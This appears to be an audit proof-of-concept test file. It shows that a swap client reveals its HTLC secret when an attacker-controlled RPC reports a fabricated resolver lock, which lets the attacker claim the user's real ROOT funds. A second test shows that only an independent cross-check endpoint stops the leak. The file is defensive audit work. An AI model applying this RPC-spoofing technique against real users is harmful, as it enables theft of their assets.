// FINDING A (High): on a SELL, the user reveals the secret (signs + broadcasts the EVM claim) as
// soon as the escrow lock READ BACK FROM THE RPC passes userChecksResolverEvmLock. The only thing
// that can catch a lying RPC is the OPTIONAL `act.evm.checkPub` cross-read, which:
//   - is absent in the Node client (scripts/e2e.mjs builds { pub, wallet, account }, no checkPub),
//   - in the web app uses the SAME wallet provider (custom(window.ethereum)); if the victim's
//     wallet and the configured rpcUrl resolve to the same (attacker) endpoint, it is not an
//     independent view at all.
// Nothing in the protocol code enforces that the second view is independent, and the claim is even
// broadcast through the same transport. A dishonest resolver that controls the user's RPC therefore
// fabricates its own "token lock for you", the user's client broadcasts the claim (handing the
// secret to the attacker's endpoint) with NO resolver capital ever at risk, and the attacker then
// claims the user's real ROOT lock. Net: the user loses the ROOT and receives nothing.
//
// Run: node --test audit3/apt/poc-sell-reveal-no-independent-check.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { advance } from "../../src/client/swap.mjs";
import { strip0x, with0x } from "../../src/protocol.mjs";
import { sellRecord, fabricatedEvmLock, stubPub, capturingWallet, DEFAULT, nowS } from "./_lib.mjs";

const secret = "a1".repeat(32);

// A market where the IceRoot side is honest (the user's own ROOT lock is really open) and the EVM
// RPC is the attacker's. The attacker's RPC reports a fabricated resolver token-lock for the user.
function attackerMarket(pub) {
  const userRoot = { kind: "htlc", state: "open", assetId: "0".repeat(64), expiryFinal: false, expiryHeight: 999999, createdHeight: 1 };
  const tip = { height: 1000, lowHeight: 1000, finalizedHeight: 500 };
  return {
    market: { escrow: "0x" + "ee".repeat(20) },
    timing: DEFAULT, minConfirmations: 1, fromBlock: 0, evmPub: pub,
    iceLock: async () => userRoot, iceStatus: async () => tip,
    iceLockAny: async () => userRoot, iceStatusAny: async () => tip,
  };
}

test("SELL: a fabricated RPC lock makes the client broadcast the claim (leak the secret) with no real resolver lock and no independent check", async () => {
  const rec = sellRecord({ secret });
  const pub = stubPub(fabricatedEvmLock(rec)); // the attacker's RPC invents the resolver's lock
  const m = attackerMarket(pub);
  const wallet = capturingWallet();

  // Node-style act.evm: { pub, wallet, account } -- NO checkPub, exactly as scripts/e2e.mjs builds it.
  await advance(m, rec, { evm: { pub, wallet, account: wallet.account }, persist: () => {} });

  const claim = wallet.calls.find((c) => c.functionName === "claim");
  assert.ok(claim, "the client signed and broadcast a claim");
  // The claim carries the raw secret, sent to the attacker-controlled transport.
  assert.equal(strip0x(claim.args[1]), secret, "the secret left the device inside the claim");
  assert.equal(rec.secretOut, true, "the client now treats the secret as public");
  console.log("  secret handed to the attacker's RPC/wallet transport:", claim.args[1]);
  console.log("  the resolver never funded any EVM lock; it can now claim the user's real ROOT with this secret");
});

test("the OPTIONAL cross-read only helps when it is a genuinely INDEPENDENT endpoint", async () => {
  // (a) checkPub that is the attacker's too (same lie) -> the claim still goes out.
  {
    const rec = sellRecord({ secret });
    const pub = stubPub(fabricatedEvmLock(rec));
    const m = attackerMarket(pub);
    const wallet = capturingWallet();
    const checkPub = stubPub(fabricatedEvmLock(rec)); // same fabricated view
    await advance(m, rec, { evm: { pub, wallet, account: wallet.account, checkPub }, persist: () => {} });
    assert.ok(wallet.calls.some((c) => c.functionName === "claim"), "a colluding second RPC does not stop the leak");
  }
  // (b) an honest independent node (no such lock) -> the client refuses, secret stays private.
  {
    const rec = sellRecord({ secret });
    const pub = stubPub(fabricatedEvmLock(rec));
    const m = attackerMarket(pub);
    const wallet = capturingWallet();
    const honest = stubPub(null); // getLock -> state 0
    await advance(m, rec, { evm: { pub, wallet, account: wallet.account, checkPub: honest }, persist: () => {} });
    assert.equal(wallet.calls.some((c) => c.functionName === "claim"), false, "an independent node prevents the reveal");
    assert.equal(rec.secretOut, false, "the secret stayed private");
    assert.match(rec.next, /sees this lock differently/);
  }
});
